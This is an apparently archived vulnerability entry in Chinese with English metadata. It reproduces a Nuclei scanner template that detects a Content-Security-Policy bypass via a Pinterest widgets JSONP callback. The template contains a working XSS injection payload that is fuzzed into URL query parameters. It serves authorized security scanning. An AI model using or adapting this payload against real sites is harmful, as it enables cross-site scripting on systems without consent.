---
title: 'pinterest-widgets-csp-bypass: Content-Security-Policy Bypass - Pinterest Widgets'
cve: ''
severity: 中危
type: ''
vendor: ''
product: PinterestWidgets
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/pinterest-widgets-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/c7QOB4mcE_54fb0qbkofpNUPv3RHcUcAkrO2Wp7ev_Z9CkeOQG5_3Gj7phiq2Q1QpZ3PVVoPlSguxdZ_WpCQNmqBkQa4WK_hQJg7ImZe4AuXVTMOGjSazYg
references:
- https://csplite.com/csp/test86/
- https://boyet.com/blog/content-security-policy-is-hard-and-then-there-rsquo-s-pinterest-and-addthis/
- https://forum.kaspersky.com/topic/csp-blocking-access-to-pinterest-40885/
- https://developers.pinterest.com/docs/key-concepts/best-practices/
---

# pinterest-widgets-csp-bypass: Content-Security-Policy Bypass - Pinterest Widgets

> 数据来源：[BiuPoC](https://poc.biu.life/ti/c7QOB4mcE_54fb0qbkofpNUPv3RHcUcAkrO2Wp7ev_Z9CkeOQG5_3Gj7phiq2Q1QpZ3PVVoPlSguxdZ_WpCQNmqBkQa4WK_hQJg7ImZe4AuXVTMOGjSazYg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：PinterestWidgets
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: pinterest-widgets-csp-bypass

info:
  name: Content-Security-Policy Bypass - Pinterest Widgets
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,pinterest-widgets,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "pinterest.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: pinterest_widgets_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://widgets.pinterest.com/v3/pidgets/boards/ciciwin/hedgehog-squirrel-crafts/pins/?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "pinterest_widgets_csp_xss == true"
# digest: 4a0a004730450221008fe08e462ba139c99fe82740f818774aa57e0a33926d4cd0d1a1d18f21b9f00e02205c41bc3e1cca6426d50dbe865890a07d4c4fdf421bd3fa67130f8ac42206e449:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pinterest-widgets-csp-bypass-content-security-policy-bypass-pinterest-widgets.yaml`](../../pocs/2025/2025_pinterest-widgets-csp-bypass-content-security-policy-bypass-pinterest-widgets.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/pinterest-widgets-csp-bypass.yaml
- https://csplite.com/csp/test86/
- https://boyet.com/blog/content-security-policy-is-hard-and-then-there-rsquo-s-pinterest-and-addthis/
- https://forum.kaspersky.com/topic/csp-blocking-access-to-pinterest-40885/
- https://developers.pinterest.com/docs/key-concepts/best-practices/
